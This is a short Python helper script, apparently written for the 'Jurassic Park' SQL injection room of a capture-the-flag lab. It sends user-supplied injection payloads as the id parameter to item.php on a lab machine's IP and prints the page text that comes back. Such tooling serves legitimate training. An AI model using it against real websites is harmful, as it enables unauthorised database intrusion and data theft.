#!/usr/bin/env python3
"""Extrai texto de respostas do endpoint SQLi da sala Jurassic Park."""

import argparse
from html.parser import HTMLParser
from urllib.parse import urlencode
from urllib.request import urlopen


class PageText(HTMLParser):
    def __init__(self):
        super().__init__()
        self.parts = []
        self.skip = False

    def handle_starttag(self, tag, attrs):
        if tag in {"style", "script"}:
            self.skip = True

    def handle_endtag(self, tag):
        if tag in {"style", "script"}:
            self.skip = False

    def handle_data(self, data):
        value = data.strip()
        if value and not self.skip:
            self.parts.append(value)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("ip", help="IP da Lab Machine")
    parser.add_argument("payload", nargs="+", help="um ou mais valores para id=")
    args = parser.parse_args()
    for payload in args.payload:
        url = f"http://{args.ip}/item.php?" + urlencode({"id": payload})
        with urlopen(url, timeout=15) as response:
            page = response.read().decode("utf-8", "replace")
        text = PageText()
        text.feed(page)
        print(f"PAYLOAD: {payload}")
        print("TEXT:", " | ".join(text.parts[-20:]))


if __name__ == "__main__":
    main()
